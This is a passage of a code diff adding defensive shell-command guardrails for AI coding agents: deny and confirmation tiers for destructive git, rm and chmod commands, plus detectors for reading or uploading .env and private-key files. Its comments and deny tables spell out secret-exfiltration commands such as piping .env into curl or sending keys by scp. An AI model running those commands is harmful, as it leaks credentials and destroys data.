+   if (!g) return false;
+   if (g.long.has(rule.longFlag)) return true;
+   if (g.sub === rule.commitSub && g.short.has(rule.commitShortFlag)) return true;
+   if (c.prefix.includes(rule.envAssign)) return true;
+   const isKey = (w) => w.split("=")[0].toLowerCase() === rule.configKey;
+   if (gitGlobalConfigs(c.words).some(isKey)) return true;
+   return g.sub === "config" && g.args.some(isKey);
+ }
+
+ /** Whether one of the first words runs a `head` of a `words` row followed by its `subwords`. */
+ function runsWords(rule, words) {
+   for (let i = 0; i < Math.min(words.length, 4); i++) {
+     if (!rule.heads.includes(words[i].replace(/^.*\//, ""))) continue;
+     if (rule.subwords.every((sw, k) => words[i + 1 + k] === sw)) return true;
+   }
+   return false;
+ }
+
+ /**
+  * `{ id, what, fix }` when a parsed command matches a non-force-push, non-root row of
+  * `SHELL_DENY_TABLE` (skipped hooks, privilege escalation, publish, repo delete, the two
+  * `bkit` admin commands), else null.
+  */
+ function hardRule(c) {
+   const g = parseGit(c.words);
+   const ops = operands(c.words.slice(1), VALUE_OPTIONS[c.program]);
+   for (const rule of SHELL_DENY_TABLE) {
+     let hit = false;
+     if (rule.kind === "git-no-verify") hit = skipsGitHooks(rule, c, g);
+     else if (rule.kind === "priv") {
+       hit = rule.programs.some(
+         (p) => c.program === p || c.prefix.some((w) => w.replace(/^.*\//, "") === p),
+       );
+     } else if (rule.kind === "program-ops") {
+       hit = rule.programs.includes(c.program) && ops[0] === rule.operand;
+     } else if (rule.kind === "gh-ops") {
+       hit =
+         c.program === rule.program && rule.subcommands.includes(`${ops[0] || ""} ${ops[1] || ""}`);
+     } else if (rule.kind === "words") hit = runsWords(rule, c.words);
+     if (hit) return { id: rule.id, what: rule.what, fix: rule.fix };
+   }
+   return null;
+ }
+
+ /**
+  * A filesystem root an operand names: `/` (also `//`, `/.`), or `~`, `$HOME` or `${HOME}` bare
+  * or followed by such slashes and dots, with an optional trailing `*`.
+  */
+ const ROOT_OPERAND = /^(?:\/[/.]*|(?:~|\$HOME|\$\{HOME\})(?:\/[/.]*)?)\*?$/;
+
+ /** The system root itself: `/`, `//`, `/.`, `/*`. */
+ const SYSTEM_ROOT = /^\/[/.]*\*?$/;
+
+ /** A chmod mode that makes a file world-writable: octal `777` / `0777` / `666`, or `a+w` / `o=rwx`. */
+ function worldWritable(mode) {
+   if (/^[0-7]{3,4}$/.test(mode)) return /[2367]$/.test(mode);
+   return mode.split(",").some((clause) => /^[ugoa]*[ao][ugoa]*[+=][rwxXst]*w/.test(clause));
+ }
+
+ /** The short letters and long names of the options before `--`, and the operands, of `words`. */
+ function optionsAndOperands(words) {
+   const args = words.slice(1);
+   const end = args.includes("--") ? args.indexOf("--") : args.length;
+   const opts = args.slice(0, end).filter((w) => w.length > 1 && w.startsWith("-"));
+   return {
+     short: new Set(opts.filter((w) => w[1] !== "-").flatMap((w) => [...w.slice(1)])),
+     long: new Set(opts.filter((w) => w[1] === "-").map((w) => w.split("=")[0])),
+     operands: operands(args),
+   };
+ }
+
+ /**
+  * Deny tier — driven by `SHELL_DENY_TABLE` (which also generates Claude's settings.json deny
+  * rows and OpenCode's bash deny map). `cmds` are the parsed commands (`shellCommands`).
+  * `{ id, what, fix }` for a blocked command, else null.
+  */
+ function denyRule(cmds) {
+   for (const c of cmds) {
+     const denied = gitDenyRule(c.words);
+     if (denied) return denied;
+     const { short, long, operands: ops } = optionsAndOperands(c.words);
+     const hard = hardRule(c);
+     if (hard) return hard;
+     for (const rule of SHELL_DENY_TABLE) {
+       // rm with both -r and -f (-rf, -fr, -Rf, -r -f, --recursive --force) on /, ~ or $HOME
+       // itself. A path below them (~/projects/x) is not matched.
+       if (
+         rule.kind === "rm-root" &&
+         c.program === rule.program &&
+         rule.shortAll.every(
+           (group, idx) =>
+             group.some((ch) => short.has(ch)) || rule.longAll[idx].some((lf) => long.has(lf)),
+         ) &&
+         ops.some((o) => ROOT_OPERAND.test(o))
+       ) {
+         return { id: rule.id, what: rule.what, fix: rule.fix };
+       }
+       if (
+         rule.kind === "chmod-root" &&
+         c.program === rule.program &&
+         (rule.shortFlags.some((ch) => short.has(ch)) ||
+           rule.longFlags.some((lf) => long.has(lf))) &&
+         worldWritable(ops[0] || "") &&
+         ops.slice(1).some((o) => SYSTEM_ROOT.test(o))
+       ) {
+         return { id: rule.id, what: rule.what, fix: rule.fix };
+       }
+     }
+   }
+   return null;
+ }
+
+ // --- Shell tiers: shared across all five guardrails hooks (bkit renders them from one
+ // source). Each host maps a tier to its own output shape and wording. Needs `fs` and `path`
+ // in scope, `shellCommands` from `guardrails-cmd.js` (plus optional `shellEditTargets` from
+ // `guardrails-shell.js`), and `parseGit`, `runsWords` and `denyRule` from `guardrails-deny.js`,
+ // above it. Also holds the network-allowlist check for curl / wget and `webfetch`.
+
+ /** A pathspec naming the whole tree (or more): `.`, `./`, `..`, `:/`. */
+ const WHOLE_TREE_PATH = /^(?:\.\.?\/?|:\/\.?)$/;
+
+ /**
+  * Declarative tier table shared by runtime `classifyShell` and install-time
+  * `.bkit/core/engine/install/shell-permissions.ts`. `tier` is `lost-work` (hard-denied while
+  * work could be lost), `production` (the one ask), `refuse-once` or `allow`. A row with
+  * `backstop: false` generates no permission-file rule. The first row a command matches wins.
+  * A `lost-work` row is hard-denied while its work is at risk, a `cleanup` row is refused once
+  * then; with nothing at risk both run in a feature worktree and are refused once in the main
+  * checkout. `always` keeps a `lost-work` row at risk. `onlyIn` limits a row to one location.
+  * A failed or timed-out check counts as at risk, and so does an absent one, except that a
+  * row's `noCheckTier` is the tier of a call that carries no check at all.
+  */
+ const SHELL_TIER_TABLE = [
+   {
+     id: "git-reset-hard",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-sub",
+     sub: "reset",
+     flags: { long: ["--hard"] },
+     what: "git reset --hard",
+   },
+   {
+     id: "git-clean",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-clean",
+     sub: "clean",
+     forceShort: "f",
+     forceLong: "--force",
+     forced: true,
+     dryRunShort: "n",
+     dryRunLong: "--dry-run",
+     commonClusters: ["-fd", "-fdx"],
+     what: "git clean",
+   },
+   {
+     id: "git-checkout-tree",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-tree",
+     sub: "checkout",
+     canonical: "-- .",
+     what: "git checkout of the whole tree",
+   },
+   {
+     id: "git-restore-tree",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-tree",
+     sub: "restore",
+     canonical: ".",
+     stagedLong: "--staged",
+     stagedShort: "S",
+     worktreeLong: "--worktree",
+     worktreeShort: "W",
+     what: "git restore of the whole tree",
+   },
+   {
+     id: "git-checkout-file",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-path",
+     sub: "checkout",
+     needsDashdash: true,
+     what: "git checkout of a file",
+   },
+   {
+     id: "git-restore-file",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-path",
+     sub: "restore",
+     noCheckTier: "refuse-once",
+     unstageOnly: { long: "--staged", short: "S", worktreeLong: "--worktree", worktreeShort: "W" },
+     what: "git restore of a file",
+   },
+   {
+     id: "git-stash-drop",
+     tier: "lost-work",
+     always: true,
+     backstop: false,
+     kind: "git-sub",
+     sub: "stash",
+     arg0: ["drop", "clear"],
+     what: "git stash drop",
+   },
+   {
+     id: "git-worktree-remove-force",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-sub",
+     sub: "worktree",
+     arg0: ["remove"],
+     flags: { long: ["--force"], short: ["f"] },
+     what: "git worktree remove --force",
+   },
+   {
+     id: "git-branch-delete",
+     tier: "lost-work",
+     backstop: false,
+     kind: "git-sub",
+     sub: "branch",
+     flags: { short: ["D"] },
+     what: "git branch -D",
+   },
+   {
+     id: "git-stash-read",
+     tier: "allow",
+     backstop: false,
+     kind: "git-sub",
+     sub: "stash",
+     arg0: ["list", "show"],
+     what: "git stash list",
+   },
+   {
+     id: "git-clean-plain",
+     tier: "refuse-once",
+     cleanup: true,
+     backstop: false,
+     kind: "git-clean",
+     sub: "clean",
+     forceShort: "f",
+     forceLong: "--force",
+     forced: false,
+     dryRunShort: "n",
+     dryRunLong: "--dry-run",
+     commonClusters: [],
+     what: "git clean",
+   },
+   {
+     id: "git-restore",
+     tier: "refuse-once",
+     cleanup: true,
+     backstop: false,
+     kind: "git-sub",
+     sub: "restore",
+     unstageOnly: { long: "--staged", short: "S", worktreeLong: "--worktree", worktreeShort: "W" },
+     what: "git restore",
+   },
+   {
+     id: "git-reset",
+     tier: "refuse-once",
+     cleanup: true,
+     backstop: false,
+     kind: "git-sub",
+     sub: "reset",
+     what: "git reset",
+   },
+   {
+     id: "git-stash-push",
+     tier: "refuse-once",
+     cleanup: true,
+     backstop: false,
+     kind: "git-sub",
+     sub: "stash",
+     arg0: ["push", "save"],
+     bare: true,
+     what: "git stash push",
+   },
+   {
+     id: "git-switch",
+     tier: "refuse-once",
+     onlyIn: "main",
+     backstop: false,
+     kind: "git-switch",
+     sub: "switch",
+     what: "a branch switch in the main checkout",
+   },
+   {
+     id: "git-checkout-switch",
+     tier: "refuse-once",
+     onlyIn: "main",
+     backstop: false,
+     kind: "git-switch",
+     sub: "checkout",
+     what: "a branch switch in the main checkout",
+   },
+   {
+     id: "decisions-apply-owner",
+     tier: "allow",
+     backstop: false,
+     kind: "decisions-owner",
+     programs: ["bkit"],
+     cliScripts: ["cli.js", "cli.ts"],
+     subwords: ["decisions", "apply"],
+     flag: "--by=owner",
+     what: "bkit decisions apply --by=owner",
+   },
+   {
+     id: "git-stash",
+     tier: "refuse-once",
+     backstop: false,
+     kind: "git-sub",
+     sub: "stash",
+     what: "git stash",
+   },
+   {
+     id: "git-push",
+     tier: "refuse-once",
+     kind: "git-sub",
+     sub: "push",
+     globalOpts: true,
+     what: "git push",
+   },
+   {
+     id: "git-rebase-interactive",
+     tier: "refuse-once",
+     kind: "git-rebase",
+     sub: "rebase",
+     shortFlag: "i",
+     longFlag: "--interactive",
+     what: "git rebase -i",
+   },
+   {
+     id: "git-filter-branch",
+     tier: "refuse-once",
+     kind: "git-sub",
+     sub: "filter-branch",
+     colonOnly: true,
+     what: "git filter-branch",
+   },
+   {
+     id: "git-config-global",
+     tier: "refuse-once",
+     backstop: false,
+     kind: "git-sub",
+     sub: "config",
+     flags: { long: ["--global", "--system"] },
+     what: "git config --global",
+   },
+   {
+     id: "brew-install",
+     tier: "refuse-once",
+     kind: "program-ops",
+     programs: ["brew"],
+     operand: "install",
+     what: "brew install",
+   },
+   {
+     id: "global-install",
+     tier: "refuse-once",
+     backstop: false,
+     kind: "global-install",
+     programs: ["npm", "pnpm", "yarn", "bun"],
+     operands: ["install", "i", "add"],
+     flags: ["-g", "--global"],
+     what: "a global package install",
+   },
+   {
+     id: "supabase-db-reset",
+     tier: "refuse-once",
+     backstop: false,
+     kind: "words",
+     heads: ["supabase"],
+     subwords: ["db", "reset"],
+     what: "supabase db reset",
+   },
+   {
+     id: "docker-compose-down",
+     tier: "refuse-once",
+     backstop: false,
+     kind: "words",
+     heads: ["docker"],
+     subwords: ["compose", "down"],
+     what: "docker compose down",
+   },
+   {
+     id: "broad-kill",
+     tier: "refuse-once",
+     backstop: false,
+     kind: "kill",
+     programs: ["pkill", "killall"],
+     what: "a broad process kill",
+   },
+   {
+     id: "gh-pr-close",
+     tier: "refuse-once",
+     kind: "gh-ops",
+     program: "gh",
+     subcommands: ["pr close"],
+   },
+   {
+     id: "gh-release-delete",
+     tier: "production",
+     kind: "gh-ops",
+     program: "gh",
+     subcommands: ["release delete"],
+   },
+   {
+     id: "tests-jump",
+     tier: "refuse-once",
+     kind: "tests-jump",
+     programs: ["bkit"],
+     cliScripts: ["cli.js", "cli.ts"],
+     subwords: ["tests", "jump"],
+     what: "bkit tests jump",
+   },
+ ];
+
+ /** The basename of a word that names a program (`/usr/bin/sudo` -> `sudo`). */
+ function programName(word) {
+   return String(word || "").replace(/^.*\//, "");
+ }
+
+ /** Whether a parsed command runs `bkit tests jump` (also `pnpm bkit ...`, `node dist/cli.js ...`). */
+ function isTestsJump(words) {
+   const rule = SHELL_TIER_TABLE.find((r) => r.kind === "tests-jump");
+   if (!rule) return false;
+   return words.some((w, i) => {
+     const base = programName(w);
+     const matchesHead = rule.programs.includes(base) || rule.cliScripts.includes(base);
+     return matchesHead && rule.subwords.every((sw, offset) => words[i + 1 + offset] === sw);
+   });
+ }
+
+ /** Whether a parsed git invocation carries one of a row's `flags` (`{ long, short }`). */
+ function gitHasFlag(g, flags) {
+   return (
+     (flags.long || []).some((f) => g.long.has(f)) || (flags.short || []).some((f) => g.short.has(f))
+   );
+ }
+
+ /** Whether a parsed git invocation matches a git row of `SHELL_TIER_TABLE`. */
+ function gitRuleHits(rule, g) {
+   if (rule.sub !== g.sub) return false;
+   if (rule.kind === "git-sub") {
+     if (rule.flags && !gitHasFlag(g, rule.flags)) return false;
+     const u = rule.unstageOnly;
+     if (u && (g.long.has(u.long) || g.short.has(u.short))) {
+       return g.long.has(u.worktreeLong) || g.short.has(u.worktreeShort);
+     }
+     return (
+       !rule.arg0 || rule.arg0.includes(g.args[0]) || (rule.bare === true && g.args[0] === undefined)
+     );
+   }
+   if (rule.kind === "git-path") {
+     const u = rule.unstageOnly;
+     if (u && (g.long.has(u.long) || g.short.has(u.short))) {
+       if (!g.long.has(u.worktreeLong) && !g.short.has(u.worktreeShort)) return false;
+     }
+     return g.args.length > 0 && (!rule.needsDashdash || g.dashdash);
+   }
+   if (rule.kind === "git-switch")
+     return rule.sub === "switch" || (!g.dashdash && g.args.length > 0);
+   if (rule.kind === "git-clean") {
+     if (g.short.has(rule.dryRunShort) || g.long.has(rule.dryRunLong)) return false;
+     return (g.short.has(rule.forceShort) || g.long.has(rule.forceLong)) === rule.forced;
+   }
+   if (rule.kind === "git-tree") {
+     if (!g.args.some((p) => WHOLE_TREE_PATH.test(p))) return false;
+     if (!rule.stagedLong) return true;
+     const staged = g.long.has(rule.stagedLong) || g.short.has(rule.stagedShort);
+     const worktree = g.long.has(rule.worktreeLong) || g.short.has(rule.worktreeShort);
+     return !staged || worktree;
+   }
+   return rule.kind === "git-rebase" && (g.short.has(rule.shortFlag) || g.long.has(rule.longFlag));
+ }
+
+ /** Whether one parsed command (`c`, its git parse `g`, its operands `ops`) matches a `SHELL_TIER_TABLE` row. */
+ function tierRuleHits(rule, c, g, ops) {
+   switch (rule.kind) {
+     case "git-sub":
+     case "git-clean":
+     case "git-tree":
+     case "git-path":
+     case "git-switch":
+     case "git-rebase":
+       return Boolean(g) && gitRuleHits(rule, g);
+     case "decisions-owner":
+       return (
+         c.words.includes(rule.flag) &&
+         c.words.some((w, i) => {
+           const base = programName(w);
+           const head = rule.programs.includes(base) || rule.cliScripts.includes(base);
+           return head && rule.subwords.every((sw, k) => c.words[i + 1 + k] === sw);
+         })
+       );
+     case "program-ops":
+       return rule.programs.includes(c.program) && ops[0] === rule.operand;
+     case "global-install":
+       return (
+         rule.programs.includes(c.program) &&
+         rule.operands.includes(ops[0]) &&
+         c.words.some((w) => rule.flags.includes(w))
+       );
+     case "kill":
+       return rule.programs.includes(c.program);
+     case "words":
+       return runsWords(rule, c.words);
+     case "gh-ops":
+       return (
+         c.program === rule.program && rule.subcommands.includes(`${ops[0] || ""} ${ops[1] || ""}`)
+       );
+     case "tests-jump":
+       return isTestsJump(c.words);
+     default:
+       return false;
+   }
+ }
+
+ /** `{ rule, g }` for the `SHELL_TIER_TABLE` row each parsed command matches first, in command order. `g` is its git parse. */
+ function tierHits(cmds, location) {
+   const out = [];
+   for (const c of cmds) {
+     const g = parseGit(c.words);
+     const ops = operands(c.words.slice(1), VALUE_OPTIONS[c.program]);
+     const rule = SHELL_TIER_TABLE.find(
+       (r) => (!r.onlyIn || r.onlyIn === location) && tierRuleHits(r, c, g, ops),
+     );
+     if (rule) out.push({ rule, g });
+   }
+   return out;
+ }
+
+ /** Whether the work a `lost-work` or `cleanup` row would touch is at risk; an absent or failed check counts as at risk. */
+ function rowAtRisk(hit, ctx) {
+   const { rule, g } = hit;
+   if (rule.always || !ctx) return true;
+   if (rule.id === "git-branch-delete") {
+     return typeof ctx.branchAtRisk !== "function" || ctx.branchAtRisk(g.args) !== false;
+   }
+   if (typeof ctx.workAtRisk !== "function") return ctx.workAtRisk !== false;
+   const flags = [...g.short].map((s) => "-" + s);
+   const paths = rule.kind === "git-path" ? g.args : [];
+   return ctx.workAtRisk(paths, flags) !== false;
+ }
+
+ /** The tier one hit takes at `location`: `hard`, `refuse-once`, `allow`, or the row's own tier. */
+ function hitTier(hit, location, ctx) {
+   const rule = hit.rule;
+   if (rule.tier !== "lost-work" && !rule.cleanup) return rule.tier;
+   // a caller with no check at all gets the row's `noCheckTier`; a check that fails counts as at risk
+   if (rule.noCheckTier && (!ctx || typeof ctx.workAtRisk !== "function")) return rule.noCheckTier;
+   const risk = rowAtRisk(hit, ctx);
+   if (rule.tier === "lost-work" && risk) return "hard";
+   return risk || location === "main" ? "refuse-once" : "allow";
+ }
+
+ /**
+  * `"key"` for a private-key file (`mayNameKeyFile`), `"env"` for an env / secrets file
+  * (`.env`, `.env.*` except `.env.example`), else null. `/` or `\` separated.
+  */
+ function secretFileKind(filePath) {
+   const p = String(filePath || "").replace(/\\/g, "/");
+   if (!p) return null;
+   if (mayNameKeyFile(p)) return "key";
+   const base = p.split("/").pop() || p;
+   if (base === ".env" || (/^\.env[.*]/.test(base) && base !== ".env.example")) return "env";
+   return null;
+ }
+
+ /** Programs that only stat, create or remove a file — naming a secret file reads nothing. */
+ const NON_READING_HEADS = new Set([
+   "ls",
+   "stat",
+   "test",
+   "[",
+   "[[",
+   "touch",
+   "rm",
+   "mv",
+   "ln",
+   "chmod",
+   "chown",
+   "mkdir",
+   "echo",
+   "printf",
+   "realpath",
+   "basename",
+   "dirname",
+ ]);
+
+ /** Programs whose last positional is the file they write (`cp .env.example .env`). */
+ const COPY_HEADS = new Set(["cp", "install", "rsync", "scp"]);
+ /** Programs whose first positional is a search pattern unless `-e` / `-f` supplies one. */
+ const PATTERN_HEADS = new Set(["grep", "egrep", "fgrep", "rg", "ag"]);
+ /** Programs whose first positional is a filter expression, never a file (`jq .key f.json`). */
+ const FILTER_HEADS = new Set(["jq", "yq"]);
+
+ /** Whether a grep / sed / awk invocation takes its pattern or script from an option. */
+ function patternFromOption(words) {
+   return words.some((w) => /^-[a-zA-Z]*[ef]/.test(w) || /^--(?:regexp|expression|file)\b/.test(w));
+ }
+
+ /**
+  * The first secret file the parsed commands read (`cat .bkit/.env`, `grep KEY .env.local`,
+  * `source .env`, `curl -d @.env ...`, `wc -l < .env`) as `{ path, kind }`, else null. Not
+  * reads: a redirect target (`> .env`), a copy destination, a grep pattern
+  * (`grep -rn ".env" docs`), a `jq` / `yq` filter, and anything `NON_READING_HEADS` runs.
+  */
+ function shellSecretRead(cmds) {
+   for (const c of cmds) {
+     const words = c.words;
+     const head = c.program;
+     if (!head || NON_READING_HEADS.has(head)) continue;
+     if (c.stdinFile && secretFileKind(c.stdinFile)) {
+       return { path: c.stdinFile, kind: secretFileKind(c.stdinFile) };
+     }
+     const positionals = words.flatMap((w, i) => (i > 0 && !w.startsWith("-") ? [i] : []));
+     const skip = new Set();
+     if (COPY_HEADS.has(head) && positionals.length > 1) skip.add(positionals.at(-1));
+     // The pattern or filter is the first operand, past option values (`grep -A 2 PATTERN`).
+     if (FILTER_HEADS.has(head) || (PATTERN_HEADS.has(head) && !patternFromOption(words))) {
+       skip.add(words.indexOf(operands(words.slice(1), VALUE_OPTIONS[head])[0], 1));
+     }
+     for (let i = 1; i < words.length; i++) {
+       if (skip.has(i)) continue;
+       // Then the whole word: a `{a,b}` glob holds a comma.
+       for (const part of [...words[i].split(/[=:@,]/), words[i]]) {
+         const kind = secretFileKind(part);
+         if (kind) return { path: part, kind };
+       }
+     }
+   }
+   return null;
+ }
+
+ /** A private-key file: `id_rsa`, `id_dsa`, `id_ecdsa`, `id_ed25519` (not `*.pub`), `*.pem`, `*.p12`, `*.pfx`, `*.key`. */
+ const PRIVATE_KEY_RE = /(?:^|\/)id_(?:rsa|dsa|ecdsa|ed25519)(?:_sk)?$|\.(?:pem|p12|pfx|key)$/i;
+ /** Programs that print the content of the files they are given. */
+ const CONTENT_READERS = new Set(
+   "cat tac nl head tail less more bat base64 base32 xxd od hexdump strings cut sort uniq fold rev paste column diff grep egrep fgrep rg ag sed awk".split(
+     " ",
+   ),
+ );
+ /** `openssl` subcommands that print the private key they read, unless told to print none. */
+ const OPENSSL_KEY_PRINTERS = new Set(["rsa", "dsa", "ec", "pkey", "pkcs8", "pkcs12", "storeutl"]);
+ /** `openssl` subcommands that print an encoding of whatever file they read with `-in`. */
+ const OPENSSL_ENCODERS = new Set(["base64", "enc", "asn1parse"]);
+ /** Names a key-file glob is tried against, and plain names a narrow glob must not match. */
+ const KEY_NAME_SAMPLES = ["id_rsa", "id_dsa", "id_ecdsa", "id_ed25519", "id_ed25519_sk"].concat(
+   ["pem", "p12", "pfx", "key"].map((ext) => "k." + ext),
+ );
+ const PLAIN_NAME_SAMPLES = ["k", "k.txt"];
+
+ /** Sanitize the inside of a `[...]` glob class so `new RegExp` never throws `SyntaxError`. */
+ function globClassSource(raw) {
+   const negated = raw.startsWith("!") || raw.startsWith("^");
+   const body = negated ? raw.slice(1) : raw;
+   const esc = (c) => c.replace(/[\\\]^-]/g, "\\$&");
+   if (!body) return "\\[" + esc(raw) + "\\]";
+   let out = "";
+   for (let i = 0; i < body.length; i++) {
+     if (i + 2 < body.length && body[i + 1] === "-") {
+       const lo = body[i];
+       const hi = body[i + 2];
+       if (lo.charCodeAt(0) <= hi.charCodeAt(0)) out += `${esc(lo)}-${esc(hi)}`;
+       i += 2;
+     } else {
+       out += esc(body[i]);
+     }
+   }
+   if (!out) return negated ? "." : "(?!.)";
+   return `[${negated ? "^" : ""}${out}]`;
+ }
+
+ /** The regex source for one shell glob: `*`, `?`, `[...]` and `{a,b}`. */
+ function globSource(glob) {
+   let re = "";
+   for (let i = 0; i < glob.length; i++) {
+     const ch = glob[i];
+     const close = ch === "[" ? glob.indexOf("]", i + 2) : ch === "{" ? glob.indexOf("}", i) : -1;
+     if (ch === "*") re += ".*";
+     else if (ch === "?") re += ".";
+     else if (ch === "[" && close > 0) re += globClassSource(glob.slice(i + 1, close));
+     else if (ch === "{" && close > 0) {
+       re +=
+         "(?:" +
+         glob
+           .slice(i + 1, close)
+           .split(",")
+           .map(globSource)
+           .join("|") +
+         ")";
+     } else re += ch.replace(/[.*+?^$()|[\]\\{}]/g, "\\$&");
+     if (close > 0 && (ch === "[" || ch === "{")) i = close;
+   }
+   return re;
+ }
+
+ /**
+  * Whether a file word names a private-key file, or is a glob that can match one: a glob
+  * under a `.ssh/` folder that can match a key name (`~/.ssh/*`, not `~/.ssh/*.pub`), or one
+  * that can match a key name and no plain name (`*.pem`, `id_rs?`, `id_{rsa,dsa}`, not `*`).
+  */
+ function mayNameKeyFile(word) {
+   const p = String(word || "").replace(/\\/g, "/");
+   if (PRIVATE_KEY_RE.test(p)) return true;
+   if (!/[*?[{]/.test(p)) return false;
+   let base = null;
+   try {
+     base = new RegExp("^" + globSource(p.split("/").pop()) + "$", "i");
+   } catch {
+     base = null;
+   }
+   if (!base) return false;
+   if (!KEY_NAME_SAMPLES.some((n) => base.test(n))) return false;
+   return /(?:^|\/)\.ssh\//.test(p) || !PLAIN_NAME_SAMPLES.some((n) => base.test(n));
+ }
+
+ /** Whether a file word names an env / secrets file (`.env`, `.env.*` except `.env.example`). */
+ function namesEnvFile(word) {
+   return secretFileKind(word) === "env";
+ }
+
+ /** Options that upload the file named by their value (`curl -T`, `wget --post-file`). */
+ const UPLOAD_OPTIONS = new Set(["-T", "--upload-file", "--post-file", "--body-file"]);
+
+ /**
+  * The file `names` accepts that one parsed command sends off the machine, else null: an
+  * `@file` word of any program (`curl -d @key.pem`, `-F f=@key.pem`), a curl / wget upload
+  * option's value, or a local source operand of `scp` / `rsync` whose destination is
+  * `host:...`.
+  */
+ function fileSentBy(c, names) {
+   const words = c.words;
+   for (let i = 1; i < words.length; i++) {
+     const at = /(?:^-[A-Za-z]|^|=)@([^;]+)/.exec(words[i]);
+     if (at && names(at[1])) return at[1];
+     const eq = words[i].startsWith("--") ? words[i].indexOf("=") : -1;
+     const [name, value] =
+       eq > 0 ? [words[i].slice(0, eq), words[i].slice(eq + 1)] : [words[i], words[i + 1]];
+     const uploads = (c.program === "curl" || c.program === "wget") && UPLOAD_OPTIONS.has(name);
+     if (uploads && names(value)) return value;
+   }
+   if (c.program !== "scp" && c.program !== "rsync") return null;
+   const remote = (w) => /^[^/]*:/.test(w);
+   const ops = operands(words.slice(1), VALUE_OPTIONS[c.program]);
+   if (ops.length < 2 || !remote(ops.at(-1))) return null;
+   return ops.slice(0, -1).find((w) => !remote(w) && names(w)) || null;
+ }
+
+ /**
+  * The key file one parsed `git` or `openssl` command prints, else null: `git show` /
+  * `git cat-file` of `rev:path`, `git diff --no-index`, an `openssl` encoder's `-in` file, or
+  * a key printer's input unless it prints only the public key or nothing (`-pubout`,
+  * `-noout`, `pkcs12 -nokeys`, each without `-text`).
+  */
+ function keyPrintedByTool(c) {
+   const words = c.words;
+   const g = parseGit(words);
+   if (g && (g.sub === "show" || g.sub === "cat-file")) {
+     const file = g.args.map((a) => a.slice(a.indexOf(":") + 1 || a.length)).find(mayNameKeyFile);
+     return file || null;
+   }
+   if (g)
+     return g.sub === "diff" && g.long.has("--no-index")
+       ? g.args.find(mayNameKeyFile) || null
+       : null;
+   if (c.program !== "openssl") return null;
+   const sub = words[1];
+   const inAt = words.findIndex((w) => w === "-in" || w.startsWith("-in="));
+   const named =
+     inAt < 0 ? null : words[inAt].startsWith("-in=") ? words[inAt].slice(4) : words[inAt + 1];
+   const input = sub === "storeutl" ? words.at(-1) : named;
+   if (!mayNameKeyFile(input)) return null;
+   if (OPENSSL_ENCODERS.has(sub)) return input;
+   if (!OPENSSL_KEY_PRINTERS.has(sub)) return null;
+   const has = (o) => words.includes(o);
+   const quiet = has("-pubout") || has("-noout") || (sub === "pkcs12" && has("-nokeys"));
+   return quiet && !has("-text") ? null : input;
+ }
+
+ /**
+  * The key file one parsed content reader prints, else null: an operand of `cat`, `head`,
+  * `grep` and the like (after a grep / sed / awk pattern unless an option supplies it, and
+  * skipping option values such as `grep -A 2`), or `dd if=`. An in-place `sed -i` prints
+  * nothing.
+  */
+ function keyPrintedByReader(c) {
+   const words = c.words;
+   if (c.program === "dd") {
+     const input = (words.find((w) => w.startsWith("if=")) || "").slice(3);
+     return mayNameKeyFile(input) ? input : null;
+   }
+   if (!CONTENT_READERS.has(c.program)) return null;
+   if (c.program === "sed" && words.some((w) => /^-[a-zA-Z]*i|^--in-place/.test(w))) return null;
+   const ops = operands(words.slice(1), VALUE_OPTIONS[c.program]);
+   const scripted = PATTERN_HEADS.has(c.program) || c.program === "sed" || c.program === "awk";
+   const files = scripted && !patternFromOption(words) ? ops.slice(1) : ops;
+   return files.find(mayNameKeyFile) || null;
+ }
+
+ /**
+  * The private-key file whose content one of the parsed commands exposes, else null:
+  * printed (a reader, a `<` input file, `git show`, `dd`, a key-printing `openssl`
+  * subcommand) or sent off the machine (`curl -d @key`, `scp key host:`). A key passed to
+  * a program that only uses it (`ssh -i`, `curl --cacert`, `openssl x509 -in`), a write
+  * destination (`-out`, `-keyout`, `ssh-keygen -f`) and a word that only names it
+  * (`git rm`, `git commit -m`, `ls`) does not expose it.
+  */
+ function privateKeyContentRead(cmds) {
+   for (const c of cmds) {
+     if (mayNameKeyFile(c.stdinFile)) return c.stdinFile;
+     const key = fileSentBy(c, mayNameKeyFile) || keyPrintedByTool(c) || keyPrintedByReader(c);
+     if (key) return key;
+   }
+   return null;
+ }
+
+ /** Whether one parsed command is a curl / wget call that sends a request body (`-d`, `-F`, `--data*`, `--post-data`, `--json`). */
+ function sendsRequestBody(c) {
+   if (c.program !== "curl" && c.program !== "wget") return false;
+   return c.words.some(
+     (w) =>
+       /^-[A-Za-z]*[dFT]$/.test(w) || /^--(?:data|form|json|post-data|body-data|upload)/.test(w),
+   );
+ }
+
+ /**
+  * The env file one of the parsed commands sends off the machine, else null: a file operand
+  * (`curl -T .env ...`, `scp .env host:`), or its values, read by one command of the line
+  * and sent by another (`curl -d "$(cat .env)" ...`, `cat .env | curl -d @- ...`), or read
+  * by a `$(…)` inside a curl / wget header or address (`curl "https://h/?k=$(cat .env)"`).
+  */
+ function envSentOffMachine(cmds) {
+   for (const c of cmds) {
+     const file = fileSentBy(c, namesEnvFile);
+     if (file) return file;
+   }
+   const sends = cmds.some(sendsRequestBody);
+   for (const c of cmds) {
+     const read = shellSecretRead([c]);
+     if (!read || read.kind !== "env") continue;
+     if (sends || substitutedIntoFetch(cmds, c)) return read.path;
+   }
+   return null;
+ }
+
+ /** Whether `inner` runs inside a `$(…)` substitution that is a word of a curl / wget call in `cmds`. */
+ function substitutedIntoFetch(cmds, inner) {
+   return cmds.some(
+     (c) =>
+       (c.program === "curl" || c.program === "wget") &&
+       c.words.some((w) => w.includes("\u0000")) &&
+       c.scope.length < inner.scope.length &&
+       c.scope.every((s, i) => inner.scope[i] === s),
+   );
+ }
+
+ /**
+  * True when some parsed command (`shellCommands`) INVOKES curl or wget, including inside
+  * `sh -c '…'`, `$(…)`, backticks and `( … )`.
+  *
+  * A token that only appears as an argument (`grep -n 'curl' file`) is not a program.
+  */
+ function usesFetch(cmds) {
+   return cmds.some((c) => c.program === "curl" || c.program === "wget");
+ }
+
+ /** Repo-relative path of the install-written network allowlist every host's hook reads. */
+ const NETWORK_ALLOWLIST_FILE = path.join(".bkit", "allowlist.json");
+
+ /**
